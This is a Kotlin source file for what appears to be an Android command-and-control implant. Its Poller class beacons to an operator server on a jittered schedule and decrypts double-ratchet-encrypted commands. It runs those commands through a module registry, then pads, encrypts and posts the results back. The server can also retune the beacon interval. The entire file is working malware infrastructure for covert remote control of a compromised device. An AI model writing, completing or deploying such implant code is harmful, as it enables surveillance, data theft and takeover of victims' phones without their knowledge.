package com.c2.implant.net

import android.content.Context
import android.util.Log
import com.c2.implant.core.*
import com.c2.implant.modules.ModuleRegistry
import kotlinx.serialization.json.*
import java.util.concurrent.atomic.AtomicBoolean
import kotlin.math.max
import kotlin.random.Random

class Poller(
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
    private val http: HttpClient,
    private val ratchet: DoubleRatchet?,
    private val registry: ModuleRegistry,
    private val ctx: Context? = null,
) {
    private val running = AtomicBoolean(false)

    @Volatile var beaconInterval: Int = cfg.beaconMin
    private val json = Json { ignoreUnknownKeys = true }

    fun start() {
        if (!running.compareAndSet(false, true)) return
        Thread { loop() }.apply {
            isDaemon = true; name = "poller"
        }.start()
    }

    fun stop() { running.set(false) }

    private fun loop() {
        while (running.get()) {
            try {
                val data = poll()
                if (data != null) handle(data)
            } catch (t: Throwable) {
                Log.w("poller", "cycle failed: ${t.message}")
            }

            val base = max(1, beaconInterval)
            val rawJitter = (base * cfg.jitterPct).toInt()
            val jitter = rawJitter.coerceIn(0, base - 1)

            val lower = base - jitter
            val upper = base + jitter + 1
            val sleep = if (upper > lower) {
                Random.nextInt(lower, upper)
            } else {
                base
            }

            try { Thread.sleep(sleep * 1000L) }
            catch (_: InterruptedException) { return }
        }
    }

    private fun persistRatchet() {
        val r = ratchet ?: return
        val c = ctx ?: return
        try { RatchetStore.save(c, r) } catch (_: Throwable) {}
    }

    private fun poll(): JsonObject? {
        val resp = http.get("poll")
        if (!resp.isSuccessful) return null
        val body = resp.body?.string() ?: return null
        return json.parseToJsonElement(body).jsonObject
    }

        private fun handle(data: JsonObject) {
        val cmdEl = data["cmd"]
        if (cmdEl == null || cmdEl is JsonNull) {
            return
        }
        val cmdToken = cmdEl.jsonPrimitive.contentOrNull
        if (cmdToken == null) {
            return
        }
        val deliveryId = data["delivery_id"]?.jsonPrimitive?.content
        val commandId = data["command_id"]?.jsonPrimitive?.content
        if (deliveryId == null || commandId == null) {
            Log.w("poller", "handle: missing delivery_id or command_id")
            return
        }
        val ratchetSeq = data["ratchet_seq"]?.jsonPrimitive?.intOrNull ?: 0
        data["beacon_interval"]?.jsonPrimitive?.intOrNull
            ?.let { beaconInterval = it }

        val plaintext = decryptCommand(stripPad(cmdToken), deliveryId, commandId)
        if (plaintext == null) {
            Log.e("poller", "decrypt failed delivery=$deliveryId cmd=$commandId ratchet=${ratchet != null}")
            return
        }
        persistRatchet()

        val result: String = try {
            kotlinx.coroutines.runBlocking { registry.dispatch(plaintext) }
        } catch (t: Throwable) {
            Log.e("poller", "dispatch failed cmd=$commandId", t)
            buildJsonObject {
                put("status", "error")
                put("error", t.message ?: t.javaClass.simpleName)
            }.toString()
        }

        val resultToken = encryptResult(result, deliveryId, commandId)
        persistRatchet()
        ack(deliveryId, commandId, ratchetSeq, resultToken)
    }

    private fun decryptCommand(token: String, deliveryId: String,
                               commandId: String): String? {
        val aad = "${cfg.deviceId}|cmd|$deliveryId:$commandId".toByteArray()
        Log.w("poller", "aadbytes=${aad.joinToString("") { "%02x".format(it) }} " +
            "aadtext=${String(aad, Charsets.UTF_8)} " +
            "tokenLen=${token.length}")
        if (ratchet == null) {
            Log.e("poller", "decrypt: ratchet is null")
            return null
        }
        val pt = ratchet.decrypt(token, aad)
        if (pt == null) {
            Log.e("poller", "decrypt: ratchet.decrypt returned null (bad MAC or AAD)")
            return null
        }
        return pt.decodeToString()
    }

    private fun encryptResult(result: String, deliveryId: String,
                              commandId: String): String {
        val aad = "${cfg.deviceId}|ack|$deliveryId:$commandId".toByteArray()
        val token = ratchet?.encrypt(result.toByteArray(), aad)
            ?: CryptoLayer.b64(result.toByteArray())
        return pad(token)
    }

    // FIX: matches server-side pad_payload in crypto_layer.py:
    //   data + pad_len zero bytes + 4-byte big-endian pad_len
    // total length is a multiple of cfg.padAlignment; if alignment <= 0, no-op.
    private fun pad(token: String): String {
        val alignment = cfg.padAlignment
        if (alignment <= 0) return token
        val raw = CryptoLayer.b64d(token)
        val padLen = (alignment - (raw.size + 4) % alignment) % alignment
        val trailer = byteArrayOf(
            ((padLen ushr 24) and 0xFF).toByte(),
            ((padLen ushr 16) and 0xFF).toByte(),
            ((padLen ushr 8) and 0xFF).toByte(),
            (padLen and 0xFF).toByte()
        )
        val padded = raw + ByteArray(padLen) + trailer
        return CryptoLayer.b64(padded)
    }

    // FIX: matches server-side unpad_payload in crypto_layer.py.
    // Reads the 4-byte big-endian trailer, strips pad_len + 4 bytes.
    // If the trailer is not a valid pad_len for this blob, returns token unchanged.
    private fun stripPad(token: String): String {
        val raw = try {
            android.util.Base64.decode(token, android.util.Base64.DEFAULT)
        } catch (_: Throwable) {
            return token
        }
        if (raw.size < 4) return token
        val padLen = ((raw[raw.size - 4].toInt() and 0xFF) shl 24) or
                     ((raw[raw.size - 3].toInt() and 0xFF) shl 16) or
                     ((raw[raw.size - 2].toInt() and 0xFF) shl 8) or
                     (raw[raw.size - 1].toInt() and 0xFF)
        if (padLen < 0 || padLen > raw.size - 4) return token
        val stripped = raw.copyOfRange(0, raw.size - 4 - padLen)
        return android.util.Base64.encodeToString(
            stripped, android.util.Base64.NO_WRAP)
    }

    private fun ack(deliveryId: String, commandId: String,
                    ratchetSeq: Int, result: String) {
        val payload = buildJsonObject {
            put("delivery_id", deliveryId)
            put("command_id", commandId)
            put("result_status", "ok")
            put("result", result)
            put("ratchet_seq", ratchetSeq)
        }.toString().toByteArray()
        try {
            val resp = http.post("ack", payload)
            Log.i("poller", "ack http=${resp.code} delivery=$deliveryId")
            resp.close()
        } catch (t: Throwable) {
            Log.e("poller", "ack threw delivery=$deliveryId", t)
        }
    }
}